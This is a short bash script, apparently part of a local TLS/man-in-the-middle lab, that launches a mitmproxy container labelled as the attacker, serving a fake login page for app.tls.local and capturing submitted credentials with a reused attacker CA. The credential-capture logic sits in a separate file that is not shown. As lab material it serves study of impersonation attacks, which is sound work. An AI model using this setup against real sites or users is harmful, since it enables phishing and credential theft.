#!/usr/bin/env bash
# Attack B — start the attacker: an impersonator that serves a FAKE login page
# for app.tls.local and captures submitted credentials.
# Reuses the attacker CA from .runtime/mitm (same attacker identity as Attack A).
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
MITER="${ROOT}/.runtime/mitm"
mkdir -p "${MITER}"

docker rm -f mitm-scam 2>/dev/null || true

echo "[..] starting attacker (fake-site) on 127.0.0.1:8080"
docker run -d --name mitm-scam --rm \
  --entrypoint mitmdump \
  -p 8080:8080 \
  -v "${MITER}:/home/mitmproxy/.mitmproxy" \
  -v "${ROOT}/shared/fake-login/index.html:/opt/fake-login.html:ro" \
  -v "${ROOT}/attacks/05-dns-credential-capture/mitm-scam.py:/opt/scam.py:ro" \
  mitmproxy/mitmproxy \
  -s /opt/scam.py --set confdir=/home/mitmproxy/.mitmproxy --ssl-insecure \
  --set connection_strategy=lazy

echo "[..] waiting for CA (first run only)"
for _ in $(seq 1 30); do
  [[ -f "${MITER}/mitmproxy-ca-cert.pem" ]] && break
  sleep 1
done

echo "[ok] attacker running on :8080. Live log: docker logs -f mitm-scam"
